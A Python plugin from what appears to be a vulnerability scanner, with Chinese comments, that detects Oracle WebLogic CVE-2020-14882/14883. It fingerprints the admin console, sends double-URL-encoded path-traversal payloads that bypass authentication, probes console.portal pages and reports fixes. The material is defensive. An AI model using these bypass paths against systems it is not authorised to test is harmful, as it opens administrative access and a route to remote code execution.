"""WebLogic RCE 检测 POC (CVE-2020-14882 + 其他)

Oracle WebLogic Server 未授权访问及远程代码执行检测。
覆盖 CVE-2020-14882 路径绕过认证 + CVE-2020-14883 任意代码执行。
"""

import asyncio
from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class WebLogicRCEPOC(BasePOC):
    tags = ["weblogic", "java", "oracle", "rce"]
    name = "WebLogic RCE (CVE-2020-14882)"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    PORTS = [7001, 7002, 80, 443, 8080, 8443]

    # WebLogic Console 指纹路径
    FINGERPRINT_PATHS = [
        "/console/login/LoginForm.jsp",
        "/console/",
    ]

    # 路径绕过 payload（CVE-2020-14882）
    # 通过双重 URL 编码绕过认证直接访问 Console
    AUTH_BYPASS_PATHS = [
        "/console/images/%252e%252e%252fconsole.portal",
        "/console/css/%252e%252e%252fconsole.portal",
        "/console/%2e%2e%2fconsole.portal",
        "/console/bea_wls_internal/classes/mejb/mejb.jar",
    ]

    # RCE 探测（通过 console.portal 触发）
    # CVE-2020-14883: 认证后通过 com.bea.core.repackaged.springframework.context.
    # 实现任意代码执行，这里用无害的探测验证 console.portal 访问
    RCE_PROBE_PATHS = [
        "/console/console.portal?_nfpb=true&_pageLabel=HomePage1",
        "/console/console.portal?_nfpb=true&_pageLabel=JMSMessagesPage",
        "/console/console.portal?_nfpb=true&_pageLabel=AppDeploymentsControlPage",
    ]

    # WebLogic 特征关键词
    WL_INDICATORS = [
        "WebLogic", "weblogic", "Oracle WebLogic",
        "Home Page", "Deployments", "JMS Servers",
        "AdminServer", "console.portal",
        "WebLogic Server Administration Console",
    ]

    async def check(self) -> Optional[bool]:
        host = self.target.host

        async def _probe_port(port: int) -> Optional[dict]:
            scheme = "https" if port in (7002, 443, 8443) else "http"
            base = f"{scheme}://{host}:{port}"
            result = {"base": base, "port": port, "fingerprint": False, "bypass": False}

            # 1. 指纹检测
            for fpath in self.FINGERPRINT_PATHS:
                url = f"{base}{fpath}"
                try:
                    resp = await self.http.get(url, use_cache=False)
                except Exception:
                    continue
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)

                # 200 或 401 都说明 Weblogic 存在
                if status in (200, 401):
                    if any(ind.lower() in text.lower() for ind in self.WL_INDICATORS):
                        result["fingerprint"] = True
                        result["console_url"] = url
                        result["console_status"] = status
                        break
                    # 也通过页面标题识别
                    if "<title>Oracle WebLogic Server" in text or "WebLogic" in text:
                        result["fingerprint"] = True
                        result["console_url"] = url
                        result["console_status"] = status
                        break

            if not result["fingerprint"]:
                # 也尝试从根路径检测
                try:
                    resp = await self.http.get(base, use_cache=False)
                except Exception:
                    return None
                if resp:
                    text = resp.get("text", "")
                    if any(ind.lower() in text.lower() for ind in self.WL_INDICATORS):
                        result["fingerprint"] = True
                        result["console_url"] = base

            if not result["fingerprint"]:
                return None

            # 2. 路径绕过探测
            for bypass_path in self.AUTH_BYPASS_PATHS:
                url = f"{base}{bypass_path}"
                try:
                    resp = await self.http.get(url, allow_redirects=False, use_cache=False)
                except Exception:
                    continue
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)

                # 200 且包含 Weblogic Console 特征 → 绕过成功
                if status == 200 and any(ind.lower() in text.lower() for ind in self.WL_INDICATORS):
                    result["bypass"] = True
                    result["bypass_url"] = url
                    result["bypass_path"] = bypass_path
                    break
                # 302 也可能是绕过（重定向到 Console）
                if status in (302, 301) and "console" in resp.get("headers", {}).get("Location", "").lower():
                    result["bypass"] = True
                    result["bypass_url"] = url
                    result["bypass_path"] = bypass_path
                    break

            # 3. 如果绕过成功，尝试 RCE 探测
            if result["bypass"]:
                for rce_path in self.RCE_PROBE_PATHS:
                    url = f"{base}{rce_path}"
                    try:
                        resp = await self.http.get(url, use_cache=False)
                    except Exception:
                        continue
                    if not resp:
                        continue
                    text = resp.get("text", "")
                    status = resp.get("status", 0)
                    if status == 200 and len(text) > 200:
                        result["rce_accessible"] = True
                        result["rce_snippet"] = text[:300]
                        break

            return result

        results = await asyncio.gather(*[_probe_port(p) for p in self.PORTS])
        hits = [r for r in results if r and r.get("fingerprint")]

        if not hits:
            return None

        best = hits[0]
        base = best["base"]

        if best.get("bypass"):
            detail = (
                f"发现 WebLogic Console 认证绕过漏洞 (CVE-2020-14882)!\n"
                f"Console 地址: {best['console_url']} (HTTP {best['console_status']})\n"
                f"绕过路径: {best['bypass_path']}\n"
                f"绕过后地址: {best['bypass_url']}"
            )
            if best.get("rce_accessible"):
                detail += (
                    "\n\nConsole 管理页面可访问，攻击者可通过 CVE-2020-14883 "
                    "部署恶意应用实现远程代码执行、反弹 Shell 等。"
                )

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=best["bypass_url"],
                detail=detail,
                evidence=best.get("rce_snippet", "") or best["bypass_path"],
                solution=(
                    "1. 立即安装 Oracle 2020 年 10 月 CPU 补丁\n"
                    "2. 临时缓解：删除 console.war 下的 images/ 和 css/ 目录\n"
                    "3. 配置 Console 访问白名单 IP\n"
                    "4. 如不使用 Console，直接删除 console.war\n"
                    "5. 升级 WebLogic 到 14.1.1.0+ 或 12.2.1.4+"
                ),
            ))
            return True

        # 仅有指纹，未绕过
        if best.get("console_status") in (401, 403):
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}（Console 已认证）",
                severity=SEVERITY_HIGH,
                target=best["console_url"],
                detail="发现 WebLogic Console，但需要认证。仍然存在暴力破解和已知漏洞风险。",
                evidence=f"Console: {best['console_url']} (HTTP {best['console_status']})",
                solution="确保 WebLogic 已安装最新补丁，启用审计日志",
            ))
            return True

        # Console 无需认证！
        if best.get("console_status") == 200:
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}（Console 未认证！）",
                severity=SEVERITY_CRITICAL,
                target=best["console_url"],
                detail="WebLogic Console 可无需认证直接访问！攻击者可直接部署应用、执行命令。",
                evidence=f"Console: {best['console_url']} HTTP 200",
                solution="立即启用 WebLogic 认证并安装最新安全补丁",
            ))
            return True

        return None
